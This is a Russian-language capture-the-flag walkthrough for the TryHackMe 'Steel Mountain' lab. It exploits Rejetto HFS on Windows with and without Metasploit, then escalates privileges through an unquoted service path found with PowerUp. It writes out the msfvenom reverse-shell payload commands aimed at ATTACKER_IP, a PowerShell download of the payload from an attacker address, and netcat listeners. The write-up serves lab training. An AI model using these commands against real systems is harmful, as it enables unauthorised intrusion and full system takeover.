# Steel Mountain

*****

<https://tryhackme.com/room/steelmountain>
Основная задача - внедрение в Windows машину через metasploit и без него. Использование скриптов для поиска возможности эскалации привилегий Windows. Эскалация привилегий в Windows


1. Смотрим source сайта. Находим первый флаг - имя файла с лучшим работником.

На 8080 порту админка HFS (Http file server - <https://www.rejetto.com/hfs/>)

2. Проведение разведки с nmap на предмет наличия открытых портов:

``sudo nmap -T 4 $IP-ADDRESS #``Обнаружены открытые порты 135,80,445,3389,8080,139,49155,47001,5985,49169,49156,49154,49153,49168 
3.Сканируем со стандартными скриптами для определения версий сервисов, ПО и прочей информации:
``sudo nmap -A 135,80,445,3389,8080,139,49155,47001,5985,49169,49156,49154,49153,49168 $IP-ADDRESS``
Получаем сведения о версии HFS. В случае атаки без использования metasploit ищем на exploit-db эксплойт для имеющейся версии rejetto HFS, 
Используем metasploit:

a. ``msfconsole search hfs # Ищем в metasploit эксплойт по ключевому слову - названию сервера``
b. ``use exploit/windows/http/rejetto_hfs_exec # Выбираем нужный эксплойт``
c. ``set RHOSTS and RPORT # Определяем необходимые переменные``
d. ``exploit # Получаем доступ к cmd целевой системы с правами пользователя от имени которого запущен и управляется HFS``
e. ``search user.txt # Ищем userflag``
f. Попытка эскалировать права с помощью getsystem обернулась неудачей.
g. Для поиска возможности эскалации прав используем PS скрипт для сбора информации о Windows системе - **PowerUp.ps1** из фреймворка [PowerSploit](https://github.com/PowerShellMafia/PowerSploit)
h. ``upload PowerUp.ps1`` ``# Загружаем скрипт на машину``
i. ``load powershell # Загружает модуль powershell для того, чтобы в последствии вызвать PS консоль``
j. ``powershell_shell # Вызовет такую консоль``
k. ``. .\PowerUp.ps1 ``
l. ``Invoke-AllChecks`` ``# Запускаем скрипт (не забываем про точку перед .\). Изучаем его вывод.``
m. Обращаем внимание на сервисы которые могут быть перезапущены текущим пользователем (**CanRestart True**) и имеют "незакавыченные" пути к исполняемым файлам. Это позволит нам остановить службу, подменить её на нужный файл, а затем заново запустить службу.
n. Создаем payload в msfvenom:

``msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4443 -e x86/shikata_ga_nai -f exe-service -o $SERVICE_NAME.exe``

o. Останавливаем нужный сервис ``sc stop $SERVICE_NAME``
p. Загружаем payload с помощью upload подменяя экзешник сервиса.
q. Запускаем сервис ``(sc start $SERVICE_NAME)`` и ловим его на локальный netcat ``(nc -lvnp 4443)``- получаем cmd с NT_AUTHORITY правами.

Без использования metasploit:

a. Получаем уязвимость на [exploit-db](https://www.exploit-db.com/exploits/39161).
b. Алгоритм работы скрипта заключается в следующем:
	1. При первом запуске он подключается к HFS по указанному адресу, а затем стучится на http://$ATTACKER_IP:80 для того, чтобы скачать nc.exe (бинарник netcat).
	2. При втором запуске открывается cmd с правами пользователя запустившего HFS.
c. Следовательно, для работы скаченного скрипта нужен бинарник netcat-a (можно взять [здесь](https://github.com/andrew-d/static-binaries/blob/master/binaries/windows/x86/ncat.exe) не забыв переименовать в nc.exe) и web сервер на 80 порту, с которого можно будет забрать nc.exe ``(python3 -m http.server 80``)
d. Создаем payload в msfvenom:

``msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4443 -e x86/shikata_ga_nai -f exe-service -o $SERVICE_NAME.exe``

e. Загружаем payload:

``powershell -c wget "``[``http://10.14.37.38/$SERVICE_NAME.exe``](http://10.14.37.38/$SERVICE_NAME.exe)`` -OutFile $SERVICE_NAME.exe"``

f. Останавливаем нужный сервис ``sc stop $SERVICE_NAME``
g. Запускаем сервис ``(sc start $SERVICE_NAME) ``и ловим его на локальный netcat ``(nc -lvnp 4443)``- получаем cmd с NT_AUTHORITY правами. 





